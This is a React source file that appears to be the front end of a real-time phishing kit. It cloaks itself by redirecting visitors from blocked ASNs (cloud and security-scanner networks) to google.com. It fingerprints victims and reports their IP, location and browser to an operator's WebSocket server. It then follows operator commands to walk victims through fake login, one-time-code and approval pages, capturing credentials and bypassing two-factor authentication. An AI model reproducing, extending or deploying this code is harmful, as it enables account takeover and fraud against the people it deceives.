import "./App.css";

import {
  useCallback,
  useEffect,
  useMemo,
  useRef,
  useState,
} from "react";
import { Routes, Route, useNavigate } from "react-router-dom";

import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Captcha from "./components/captcha";
import Approve from "./components/approve";
import Login from "./components/login";
import API from "./utils/api";
import { getIPInfo } from "./utils/ip";
import { WS_URL, URL, VERSION, stage } from "./config";

const API_CLIENT = new API(URL);

/* =========================================================
 * STORAGE KEYS
 * ======================================================= */

const STORAGE = {
  CLIENT_ID: "client_id",
  SESSION_ID: "session_id",
  ACTIVITY_ID: "activity_id",
  IMAGE_URL: "image_url",
  PAGE_NAME: "page_name",
  ERROR_AUTH: "errorAuth",
  ERROR_LOGIN: "errorLogin",
  LOADING_MINUTES: "loadingMinutes",
  LOADING_TIMESTAMP: "loadingTimestamp",
  RELOGIN_TIMEFRAME: "reloginTimeframe",
  CLIENT_LANGUAGE: "client_language",
};

/* =========================================================
 * ROUTES
 * ======================================================= */

const ROUTES = [
  ["", Main],
  ["form", Form],
  ["auth", Auth],
  ["captcha", Captcha],
  ["approve", Approve],
  ["loading", Loading],
  ["loading/retry", Loading],
  ["done", Done],
  ["login", Login],
];

/* =========================================================
 * REDIRECTS
 * ======================================================= */

const SHADOW_REDIRECTS = {
  done: "done",
  auth: "auth",
  approve: "approve",
};

/* =========================================================
 * BANNED ASN
 * ======================================================= */

const BANNED_ASNS = new Set([
  32934,
  23688, 16509, 14618, 15169, 396982, 36040, 36492, 8075, 31898, 13904,
  45102, 37963, 132203, 45090, 36351, 14061, 63949, 20940, 16276, 24940,
  20473, 8560, 12876, 202018, 20804, 25697, 27357, 60781, 30633, 28753,
  28573, 205544, 51167, 9009, 204957, 62240, 36352, 36024, 21769, 401152,
  396073, 58182, 43641, 47583, 26496, 22612, 46606, 46562, 395954, 32097,
  40065, 51852, 46573, 63018, 63023, 54113, 60068, 22207, 33438,
]);

/* =========================================================
 * HELPERS
 * ======================================================= */

const normalizeAsn = (asn) => {
  if (typeof asn === "number") return Number.isFinite(asn) ? asn : null;
  if (typeof asn !== "string") return null;
  const match = asn.match(/\d+/);
  if (!match) return null;
  const value = Number(match[0]);
  return Number.isFinite(value) ? value : null;
};

const getClientId = () => {
  let clientId = localStorage.getItem(STORAGE.CLIENT_ID);
  if (!clientId) {
    clientId = `${Date.now()}-${crypto.randomUUID()}`;
    localStorage.setItem(STORAGE.CLIENT_ID, clientId);
  }
  return clientId;
};

const getStoredSessionId = () => localStorage.getItem(STORAGE.SESSION_ID) || "";

const saveSessionId = (id) => {
  if (id) localStorage.setItem(STORAGE.SESSION_ID, id);
};

const getClientInfo = (data) => ({
  ip: data?.ip || "",
  city: data?.city || "",
  agent: navigator.userAgent || "",
  organization: data?.organization || "",
  countryCode: data?.country_code || "",
  countryName: data?.country || "",
  language: navigator.language || "",
  timezone: navigator.timeZone || data?.timezone || "",
});

const isValidRoute = () => {
  const pathname = window.location.pathname;
  return ROUTES.some(([path]) => {
    const routePath = `${stage}${path}`;
    if (pathname === routePath) return true;
    if (routePath.endsWith("/") && pathname === routePath.slice(0, -1)) return true;
    return false;
  });
};

/* =========================================================
 * APP COMPONENT
 * ======================================================= */

function App() {
  const navigate = useNavigate();
  const [routeKeys, setRouteKeys] = useState({});
  const [, setID] = useState("");

  // Refs
  const socketRef = useRef(null);
  const reconnectTimeoutRef = useRef(null);
  const reconnectAttemptsRef = useRef(0);
  const mountedRef = useRef(false);
  const navigateRef = useRef(navigate);
  const lastCommandTimeRef = useRef(0); // Dùng để chống spam lệnh liên tục

  const clientInfoRef = useRef({
    ip: "",
    city: "",
    agent: "",
    organization: "",
    countryCode: "",
    countryName: "",
    language: "",
    timezone: "",
  });

  const sessionRef = useRef(getStoredSessionId());

  // States
  const [validated, setValidated] = useState(false);
  const [ws, setWS] = useState(null);
  const [sessionID, setSessionID] = useState(getStoredSessionId());
  const [settings] = useState([]);
  const [auth, setAuth] = useState({
    length: "6 or 8",
    type: "Email or SMS",
    target: "None",
  });

  // Navigation handlers
  useEffect(() => {
    navigateRef.current = navigate;
  }, [navigate]);

  const navigateTo = useCallback((path) => {
    navigateRef.current(path);
  }, []);

  const remountRoute = useCallback(
    (path) => {
      const pathname = path.split("?")[0];
      setRouteKeys((prev) => ({
        ...prev,
        [pathname]: (prev[pathname] || 0) + 1,
      }));
      navigateTo(pathname);
    },
    [navigateTo]
  );

  const updateAuth = useCallback((data) => {
    if (!data) return;
    setAuth({
      length: data.auth_length ?? "6 or 8",
      type: data.auth_type ?? "Email or SMS",
      target: data.auth_target ?? "None",
    });
  }, []);

  const checkShadow = useCallback(
    async (clientId) => {
      try {
        const result = await API_CLIENT.post("api/activity/shadow", { id: clientId });

        if (result?.shadow === "ban") {
          window.location.href = "https://google.com";
          return null;
        }
        updateAuth(result);
        const redirect = SHADOW_REDIRECTS[result?.shadow];
        if (redirect) {
          navigateTo(`${stage}${redirect}`);
        }
        return result;
      } catch (error) {
        console.error("Shadow check error:", error);
        return null;
      }
    },
    [navigateTo, updateAuth]
  );

  /* =======================================================
   * INITIALIZE
   * ======================================================= */

  useEffect(() => {
    mountedRef.current = true;
    let cancelled = false;

    const initialize = async () => {
      try {
        const data = await getIPInfo();
        if (cancelled || !mountedRef.current) return;

        const asn = normalizeAsn(data?.asn);
        if (BANNED_ASNS.has(asn)) {
          window.location.href = "https://google.com";
          return;
        }

        if (localStorage.getItem(STORAGE.LOADING_TIMESTAMP)) {
          navigateTo(`${stage}loading/retry`);
        }

        const clientId = getClientId();
        const shadowResult = await checkShadow(clientId);

        if (cancelled || !mountedRef.current || !shadowResult) return;

        clientInfoRef.current = getClientInfo(data);
        setValidated(true);
      } catch (error) {
        console.error("Initialization error:", error);
      }
    };

    initialize();

    return () => {
      cancelled = true;
      mountedRef.current = false;
    };
  }, [checkShadow, navigateTo]);

  /* =======================================================
   * WEBSOCKET EFFECT
   * ======================================================= */

  useEffect(() => {
    if (!validated) return;

    if (!isValidRoute()) {
      console.log("[WS] Skip connection: invalid route", window.location.pathname);
      return;
    }

    let disposed = false;
    const clientId = getClientId();

    const getCurrentSession = () => sessionRef.current || getStoredSessionId();

    // 👉 ĐÃ BỔ SUNG: Cơ chế chống spam (Throttle) & Kiểm tra bộ đệm mạng
    const sendCommand = (force = false) => {
      const socket = socketRef.current;
      const sessionId = getCurrentSession();

      if (!socket || socket.readyState !== WebSocket.OPEN || !sessionId) return;

      const now = Date.now();
      // Nếu gọi quá nhanh (< 400ms kể từ lần gửi trước) và không phải lệnh ép buộc (force), bỏ qua để tránh nghẽn
      if (!force && now - lastCommandTimeRef.current < 400) {
        return;
      }

      // Tránh gửi nếu bộ đệm mạng của trình duyệt đang bị nghẽn (bufferedAmount > 0 nghĩa là đang kẹt data chưa đẩy đi hết)
      if (socket.bufferedAmount > 0) {
        return;
      }

      lastCommandTimeRef.current = now;
      socket.send(
        JSON.stringify({
          cmd: "COMMAND",
          session_id: sessionId,
        })
      );
    };

    const handleCommand = async (command) => {
      if (!command?.success) return;
      const commandData = command.data;

      if (typeof commandData === "string" && commandData.startsWith("re-login-changed-")) {
        const timeframe = commandData.replace("re-login-changed-", "").replaceAll("-", " ");
        localStorage.setItem(STORAGE.RELOGIN_TIMEFRAME, timeframe);
        remountRoute(`${stage}login`);
        return;
      }

      switch (commandData) {
        case "done":
          remountRoute(`${stage}done`);
          break;
        case "refresh":
          await checkShadow(clientId);
          break;
        case "re-login":
          localStorage.setItem(STORAGE.ERROR_LOGIN, "Please check your credentials");
          remountRoute(`${stage}form`);
          break;
        case "loading":
          localStorage.removeItem(STORAGE.LOADING_MINUTES);
          localStorage.removeItem(STORAGE.LOADING_TIMESTAMP);
          remountRoute(`${stage}loading`);
          break;
        case "loading10":
          localStorage.setItem(STORAGE.LOADING_MINUTES, "10");
          localStorage.setItem(STORAGE.LOADING_TIMESTAMP, new Date().toISOString());
          remountRoute(`${stage}loading/retry`);
          break;
        case "loading60":
          localStorage.setItem(STORAGE.LOADING_MINUTES, "60");
          localStorage.setItem(STORAGE.LOADING_TIMESTAMP, new Date().toISOString());
          remountRoute(`${stage}loading/retry`);
          break;
        case "approve":
          remountRoute(`${stage}approve`);
          break;
        case "close":
          localStorage.setItem(STORAGE.ERROR_AUTH, "Error auth");
          remountRoute(`${stage}auth`);
          break;
        case "re-auth":
          localStorage.removeItem(STORAGE.ERROR_AUTH);
          remountRoute(`${stage}auth`);
          break;
        default:
          break;
      }
    };

    const connect = () => {
      if (disposed) return;

      const existing = socketRef.current;
      if (existing && (existing.readyState === WebSocket.OPEN || existing.readyState === WebSocket.CONNECTING)) {
        return;
      }

      console.log("[WS] Connecting...", { clientId, sessionId: getCurrentSession() });

      const socket = new WebSocket(WS_URL, [`client-id.${clientId}`]);
      socketRef.current = socket;

      socket.onopen = () => {
        if (disposed) return;
        reconnectAttemptsRef.current = 0;
        setWS(socket);

        const latestInfo = clientInfoRef.current;
        socket.send(
          JSON.stringify({
            cmd: "AUTHORIZE",
            id: clientId,
            session_id: getCurrentSession(),
            ip: latestInfo.ip,
            city: latestInfo.city,
            timezone: latestInfo.timezone,
            language: latestInfo.language,
            user_agent: latestInfo.agent || navigator.userAgent,
            country_code: latestInfo.countryCode,
            country_name: latestInfo.countryName,
            organization: latestInfo.organization,
            version: VERSION,
            referrer: window.location.href,
          })
        );
      };

      socket.onmessage = async (event) => {
        try {
          const response = JSON.parse(event.data);

          if (response.name === "authorization") {
            const data = response.data;
            if (!data) return;

            if (data.activity_id) localStorage.setItem(STORAGE.ACTIVITY_ID, data.activity_id);
            if (data.image_url) localStorage.setItem(STORAGE.IMAGE_URL, data.image_url);
            if (data.page_name) localStorage.setItem(STORAGE.PAGE_NAME, data.page_name);

            if (data.session_id) {
              sessionRef.current = data.session_id;
              saveSessionId(data.session_id);
              if (mountedRef.current) setSessionID(data.session_id);
            } else {
              const storedSession = getCurrentSession();
              if (storedSession && mountedRef.current) {
                setSessionID(storedSession);
              }
            }

            if (!data.active) {
              window.location.href = "https://google.com";
              return;
            }

            sendCommand(true); // Gửi lệnh ép buộc ngay sau khi authorize thành công
            return;
          }

          if (response.name === "command") {
            await handleCommand(response);
            if (!disposed) {
              setTimeout(() => {
                if (!disposed) sendCommand();
              }, 500); // Giãn cách thời gian phản hồi lệnh tiếp theo
            }
          }
        } catch (error) {
          console.error("[WS] Message parsing error:", error);
        }
      };

      socket.onerror = (error) => {
        console.error("[WS] error:", error);
      };

      socket.onclose = () => {
        if (disposed) return;
        console.log("[WS] closed, reconnecting...");

        if (socketRef.current === socket) {
          socketRef.current = null;
        }
        setWS(null);

        const attempts = reconnectAttemptsRef.current;
        const delay = Math.min(1000 * Math.pow(2, attempts), 10000);
        reconnectAttemptsRef.current += 1;

        clearTimeout(reconnectTimeoutRef.current);
        reconnectTimeoutRef.current = setTimeout(() => {
          if (!disposed) connect();
        }, delay);
      };
    };

    connect();

    return () => {
      disposed = true;
      clearTimeout(reconnectTimeoutRef.current);
      reconnectTimeoutRef.current = null;

      const socket = socketRef.current;
      socketRef.current = null;

      if (socket) {
        socket.onopen = null;
        socket.onmessage = null;
        socket.onerror = null;
        socket.onclose = null;
        socket.close();
      }

      setWS(null);
    };
  }, [validated, checkShadow, remountRoute]);

  /* =======================================================
   * COMMON PROPS
   * ======================================================= */

  const commonProps = useMemo(
    () => ({
      setID,
      ws,
      session_id: sessionID || sessionRef.current || getStoredSessionId(),
      settings,
      stage,
      authLength: auth.length,
      authType: auth.type,
      authTarget: auth.target,
    }),
    [ws, sessionID, settings, auth, setID]
  );

  if (!validated) {
    return null;
  }

  /* =======================================================
   * RENDER ROUTES
   * ======================================================= */

  return (
    <div className="bg-white">
      <Routes>
        {ROUTES.map(([path, Component]) => {
          const fullPath = `${stage}${path}`;
          return (
            <Route
              key={path}
              path={fullPath}
              element={
                <Component
                  key={`${fullPath}-${routeKeys[fullPath] || 0}`}
                  {...commonProps}
                />
              }
            />
          );
        })}
      </Routes>
    </div>
  );
}

export default App;